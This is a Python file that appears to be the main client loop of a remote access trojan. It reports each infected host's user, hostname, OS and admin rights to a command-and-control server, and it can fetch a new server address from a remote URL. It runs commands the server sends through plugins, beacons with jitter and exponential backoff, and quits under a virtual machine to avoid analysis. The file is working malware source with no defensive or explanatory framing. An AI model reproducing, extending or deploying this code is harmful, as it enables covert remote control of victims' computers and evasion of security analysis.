import os, sys, time, socket, random, platform, ctypes, threading
import config
from core.proto import send, recv
from core.loader import load_plugins

REGISTRY = load_plugins()
_SEND_LOCK = threading.Lock()


def _send(sock, obj):
    with _SEND_LOCK:
        send(sock, obj)


def _fingerprint():
    user = os.environ.get("USERNAME", "user")
    host = socket.gethostname()
    return f"{user}@{host} [{platform.system()} {platform.release()}]"


def _is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def _dispatch(cmd, args):
    hit = REGISTRY.get(cmd)
    if not hit:
        return {"ok": False, "error": f"unknown: {cmd}"}
    name, fn = hit
    try:
        out = fn(args)
        if isinstance(out, dict):
            out.setdefault("ok", "error" not in out)
            return out
        return {"ok": True, "output": "" if out is None else str(out)}
    except Exception as e:
        return {"ok": False, "error": f"{name}: {e}"}


def _worker(sock, rid, cmd, args):
    result = _dispatch(cmd, args)
    if rid is not None:
        result["id"] = rid
    try:
        _send(sock, result)
    except Exception:
        pass


def _fetch_config():
    url = getattr(config, "CONFIG_URL", "") or ""
    if not url:
        return None
    try:
        import urllib.request
        with urllib.request.urlopen(url, timeout=10) as r:
            raw = r.read(4096).decode("utf-8", "replace").strip()
        if ":" in raw:
            host, port = raw.rsplit(":", 1)
            host = host.strip().replace("http://", "").replace("https://", "").strip("/")
            port = int(port.strip())
            if host and 1 <= port <= 65535:
                return host, port
    except Exception:
        pass
    return None


def _connect():
    host = config.HOST
    order = [config.PORT] + [p for p in config.FALLBACK_PORTS if p != config.PORT]
    remote = _fetch_config()
    if remote:
        host, port = remote
        order = [port]
    for port in order:
        try:
            s = socket.create_connection((host, port), timeout=6)
            s.settimeout(None)
            try:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
                if hasattr(socket, "SIO_KEEPALIVE_VALS"):
                    s.ioctl(socket.SIO_KEEPALIVE_VALS, (1, 30000, 5000))
            except Exception:
                pass
            return s
        except OSError:
            continue
    return None


def _session():
    sock = _connect()
    if sock is None:
        return False
    try:
        _send(sock, {
            "tag": config.TAG, "token": config.REQ_TOKEN, "fp": _fingerprint(),
            "user": os.environ.get("USERNAME", "user"), "host": socket.gethostname(),
            "admin": _is_admin(), "cmds": sorted(REGISTRY.keys()),
            "pid": os.getpid(), "os": platform.platform(),
        })
        while True:
            packet = recv(sock)
            if packet is None:
                return True
            cmd = packet.get("cmd")
            args = packet.get("args") or []
            rid = packet.get("id")
            if cmd in ("exit", "quit"):
                _send(sock, {"ok": True, "output": "bye", "id": rid})
                return True
            if cmd == "ping":
                _send(sock, {"ok": True, "output": "pong", "id": rid})
                continue
            threading.Thread(target=_worker, args=(sock, rid, cmd, args), daemon=True).start()
    except (ConnectionError, OSError, ValueError):
        return True
    finally:
        try:
            sock.close()
        except Exception:
            pass


def _single_instance():
    try:
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        k32.CreateMutexW.restype = ctypes.c_void_p
        k32.CreateMutexW.argtypes = [ctypes.c_void_p, ctypes.c_bool, ctypes.c_wchar_p]
        ctypes.set_last_error(0)
        h = k32.CreateMutexW(None, False, config.MUTEX)
        err = ctypes.get_last_error()
        if not h:
            return True
        if err == 183 and os.environ.get("ITTIHAD_RESTARTED") != "1":
            return False
        _single_instance.handle = h
        return True
    except Exception:
        return True


def main():
    if os.environ.get("ITTIHAD_RESTARTED") == "1":
        time.sleep(1.2)
    if getattr(config, "ANTI_VM", False):
        try:
            from plugins import evasion
            if evasion.is_vm():
                return
        except Exception:
            pass
    if not _single_instance():
        return
    delay = max(1.0, float(config.RECONNECT))
    cap = float(getattr(config, "MAX_BACKOFF", 60))
    while True:
        _session()
        time.sleep(delay + random.uniform(0, delay * float(config.BEACON_JITTER)))
        delay = min(delay * 1.7, cap)


if __name__ == "__main__":
    main()
